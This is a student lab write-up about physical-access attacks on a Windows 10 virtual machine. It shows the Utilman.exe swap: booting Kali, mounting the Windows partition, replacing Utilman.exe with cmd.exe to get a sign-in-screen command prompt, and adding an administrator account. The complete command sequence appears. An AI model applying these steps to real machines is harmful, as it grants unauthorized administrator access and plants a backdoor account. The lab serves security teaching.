# Assignment Description
In this assignment, we focused on exploiting physical access.

***
# Notes

Although we couldn't do this lab in person, we did it virtual which had a similar experience. We used VMware and had Windows 10 VM with a Kali virtual cd to boot to. To begin, we just boot windows to ensure its working. Then switch over to our Kali VM, in which if done correctly, can allow us access to the windows boot files and system32. As seen in the file below, that disk is our windows boot.

![image](https://github.com/user-attachments/assets/3953a2de-962e-47de-9317-06696636c67f)

With this, well run a few commands below in order to exploit the system32. First well create a new directory in order to store everything and system32. Now with the third command we move the main directory into into the system32 directory.

```mkdir OSMount```

```mount -o rw /dev/sda2 OSMount```

```cd OSMount/Windows/System32```

With that, we have two more commands to run in order to allow us to access the command prompt via the sign in page on our windows machine. Run the two below, and then sign off and go back into the windows machine.

```mv Utilman.exe Manutil.exe```

```cp cmd.exe Utilman.exe```

Booting into the system, we can now access the command prompt by using the ease of access button on the bottom right.

![image](https://github.com/user-attachments/assets/f2e1accc-92a5-451c-9ae1-87651a501f7e)

With this, lets add a new admin user! 

```net user kali [Password] /add```

```net localgroup administrators kali /add```

Now reset the machine and you'll see our new user.

![image](https://github.com/user-attachments/assets/61a034bb-7721-42c6-9e7f-701d48f2e9c7)

Lastly, lets clean up our mess with a few commands.

```rm Utilman.exe```

```mv Manutil.exe Utilman.exe```